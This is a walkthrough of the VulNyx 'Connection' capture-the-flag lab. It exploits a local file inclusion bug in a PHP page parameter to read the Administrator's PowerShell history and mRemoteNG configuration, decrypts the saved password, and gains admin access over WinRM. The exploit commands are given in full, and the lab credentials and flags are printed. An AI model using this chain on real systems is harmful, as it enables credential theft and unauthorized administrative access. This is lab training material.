+++
title = "Connection - Walkthrough"
date = "2026-11-03"
author = "nvru"
description = "Walkthrough for the VulNyx Connection machine."
tags = [
  "ctf",
  "walkthrough",
  "vulnyx",
  "windows",
  "apache",
  "php",
  "lfi",
  "smb",
  "mremoteNG",
  "credential-discovery",
  "password-decryption",
  "winrm",
  "hard"
]
draft = false
+++

## Overview

- **Platform**: `VulNyx`
- **Difficulty**: `Hard`
- **OS**: `Windows`
- **Attacker IP:** `10.10.10.2`
- **Target Machine IP:** `10.10.10.12`

The objective was to enumerate the target, identify the LFI vulnerability, recover the Administrator's credentials, and obtain Administrator access through WinRM.

---

## Enumeration

### Port Scanning

I started with RustScan to identify exposed ports and running services.

```bash
rustscan -a 10.10.10.12 -b 500 -- -sC -sV -A -oN nmap/init
```

### Results

```text
PORT      STATE SERVICE       REASON  VERSION
80/tcp    open  http          syn-ack Apache httpd 2.4.58 ((Win64) OpenSSL/3.1.3 PHP/8.2.12)
135/tcp   open  msrpc         syn-ack Microsoft Windows RPC
139/tcp   open  netbios-ssn   syn-ack Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds? syn-ack
5985/tcp  open  http          syn-ack Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
47001/tcp open  http          syn-ack Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
49664/tcp open  msrpc         syn-ack Microsoft Windows RPC
49665/tcp open  msrpc         syn-ack Microsoft Windows RPC
49666/tcp open  msrpc         syn-ack Microsoft Windows RPC
49667/tcp open  msrpc         syn-ack Microsoft Windows RPC
49668/tcp open  msrpc         syn-ack Microsoft Windows RPC
49669/tcp open  msrpc         syn-ack Microsoft Windows RPC
49670/tcp open  msrpc         syn-ack Microsoft Windows RPC
```

The scan revealed several interesting services:

- **80/tcp:** Apache 2.4.58 running on Windows with PHP 8.2.12.
- **135/tcp:** Microsoft RPC.
- **139/tcp:** NetBIOS.
- **445/tcp:** SMB.
- **5985/tcp:** WinRM.
- **47001/tcp:** Microsoft HTTPAPI.
- **49664-49670/tcp:** Dynamic RPC ports.

The NetBIOS information revealed the machine name:

```text
CONNECTION
```

SMB signing was enabled but not required.

The web server looked like the most interesting starting point, so I decided to investigate HTTP first.

![HTTP service](/images/vulnyx/connection/http.png)

### SMB Enumeration

I started by checking the SMB version and server information using NetExec.

```bash
nxc smb 10.10.10.12
```

![Checking SMB version](/images/vulnyx/connection/check_version.png)

I also attempted to list available shares anonymously.

```bash
smbclient -NL //10.10.10.12/
```

However, anonymous share enumeration was not allowed.

![SMBClient enumeration](/images/vulnyx/connection/smbclient.png)

I tried another approach using smbmap:

```bash
smbmap --no-banner -H 10.10.10.12
```

This did not reveal anything useful either.

![SMBMap enumeration](/images/vulnyx/connection/smbmap.png)

Since SMB was not providing useful information, I decided to continue investigating the web application.

---

## Initial Access

### Discovering Local File Inclusion

The website was accessible and appeared to be functioning correctly.

While browsing its pages, I checked the About Us section and noticed something interesting about the URL:

```text
http://10.10.10.12/page.php?section=about.html
```

The `section` parameter looked suspicious because it appeared to control which page was loaded.

My first thought was Local File Inclusion (LFI).

![Discovering LFI](/images/vulnyx/connection/90_lfi.png)

I tested the parameter using a Windows path wordlist and discovered that the following file could be accessed:

```bash
ffuf -u 'http://10.10.10.12/page.php?section=FUZZ' -w /usr/share/seclist/Fuzzing/LFI/Windows/Windows-Paths.txt -ac
```

```text
C:\Windows\System32\drivers\etc\hosts
```

I confirmed that the file contents could be retrieved through the vulnerable parameter.

```bash
curl -s 'http://10.10.10.12/page.php?section=C:\Windows\System32\drivers\etc\hosts'
```

![Reading the Windows hosts file](/images/vulnyx/connection/etc_hosts.png)

This confirmed that the application was vulnerable to LFI.

### Searching for Interesting Files

Instead of immediately brute-forcing random file paths, I decided to follow the same approach I usually use on Unix-Like machines.

One of the first things I check during Unix-Like enumeration is shell history.

Windows has a similar concept through PowerShell's PSReadLine history file.

I checked the Administrator's history at:

```text
C:\Users\Administrator\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
```

![Administrator PowerShell history](/images/vulnyx/connection/history.png)

It worked!

I discovered the following commands in the Administrator's PowerShell history:

```powershell
whoami
ipconfig
cd C:\Users\Administrator\Desktop\
msiexec.exe /i ".\mRemoteNG-Installer-1.76.20.24615.msi"
Remove-Item ".\mRemoteNG-Installer-1.76.20.24615.msi" -Force
Restart-Computer -Force
```

This was an interesting discovery.

The Administrator had installed **mRemoteNG**, a remote connection management application used to manage connections such as RDP, SSH, VNC, and other protocols.

This gave me a new direction to investigate.

### Finding the mRemoteNG Configuration File

I searched online for the default mRemoteNG configuration file location.

I found that the configuration file is typically stored at:

![Discovering the mRemoteNG configuration](/images/vulnyx/connection/google.png)

```text
C:\Users\<USERNAME>\AppData\Roaming\mRemoteNG\confCons.xml
```

Since the Administrator had installed mRemoteNG, I checked the corresponding path in the Administrator's profile.

The file was accessible through the LFI vulnerability, so I downloaded it for inspection.

The configuration file contained saved connection information.

After inspecting the XML file, I discovered an encrypted Administrator password.

![Encrypted mRemoteNG password](/images/vulnyx/connection/enc_pass.png)

The encrypted value was:

```text
RUQ0nzfeIV11g9eDodO74bdInTIu3LE0OAn3P+tWkNKEoAJWViqGx1us4kMsy4JmmY37UlrxPREoaYlTT+JY4YCnTlogYypQ
```

Of course, the password was encrypted, so I needed to find a way to decrypt it.

---

## Credential Recovery

### Decrypting the mRemoteNG Password

I searched for tools that could decrypt mRemoteNG configuration passwords.

During my research, I found this article:

[Exploiting mRemoteNG](https://vk9-sec.com/exploiting-mremoteng/)

It referenced a Python tool called:

[mRemoteNG-Decrypt](https://github.com/haseebT/mRemoteNG-Decrypt)

I cloned the repository:

```bash
git clone https://github.com/haseebT/mRemoteNG-Decrypt
```

The tool was a relatively small Python script, consisting of approximately 48 lines.

I created a virtual environment and installed its dependencies.

```bash
python3 -m venv mRemoteNG-Decrypt/.venv

source mRemoteNG-Decrypt/.venv/bin/activate

python -m pip install pycryptodomex
```

**Note:** The script imports `Cryptodome.Cipher`, so `pycryptodomex` is required rather than `pycryptodome`.

I then used the tool to decrypt the recovered password.

```bash
python mRemoteNG-Decrypt/mremoteng_decrypt.py -s 'ENCRYPTED_PASSWORD'
```

![Decrypting the password](/images/vulnyx/connection/dec_pass.png)

The decrypted password was:

```text
TheConnectionPassword123
```

This appeared to be the Administrator's password.

---

## Administrator Access

### Connecting Through WinRM

Since port 5985 was open, I decided to try authenticating through WinRM using the recovered credentials.

I used `evil-winrm-py`:

```bash
evil-winrm-py --ip 10.10.10.12 --user administrator --password 'TheConnectionPassword123'
```

The authentication was successful!

![Successful WinRM connection](/images/vulnyx/connection/evil_winrm.png)

I now had a shell as Administrator.

### Retrieving the Flags

After obtaining Administrator access, I checked the Desktop directory.

I found the flags there.

![Flags](/images/vulnyx/connection/flags.png)

---

## Attack Path Summary

1. Enumerate the target and discover exposed services.
2. Identify Apache running on Windows with PHP 8.2.12.
3. Enumerate SMB, but discover that anonymous access is restricted.
4. Investigate the web application.
5. Discover an LFI vulnerability through the `section` parameter.
6. Use LFI to read the Administrator's PowerShell history.
7. Discover that mRemoteNG had been installed.
8. Locate the Administrator's mRemoteNG configuration file.
9. Recover the encrypted Administrator password.
10. Decrypt the password using mRemoteNG-Decrypt.
11. Authenticate through WinRM.
12. Obtain Administrator access and retrieve the flags.

---

## Key Takeaways

- Always investigate suspicious URL parameters, especially those that appear to load files or pages.
- Windows LFI testing should include Windows-specific file paths.
- Do not forget Windows PowerShell history files during enumeration.
- PowerShell history can reveal previous administrative activities, installed applications, and potentially sensitive information.
- Remote connection managers such as mRemoteNG may store sensitive connection credentials.
- Encrypted credentials in application configuration files should not automatically be considered safe.
- Always check WinRM when ports 5985 or 5986 are exposed.
- SMB enumeration is worth investigating, even when anonymous access is restricted.

This machine was a great example of how a simple LFI vulnerability can lead to sensitive information disclosure and eventually full administrative access.

The most interesting part for me was discovering the Administrator's PowerShell history. Instead of blindly searching for files, checking what the Administrator had previously done gave me a clear direction and led me directly to the mRemoteNG configuration file.

## Credentials

```text
Administrator:TheConnectionPassword123
```

## Flags

```text
user: b9119ed110ad3219000910942d111af1
root: 6b74258c9e58df62317ed9ae6521637f
```
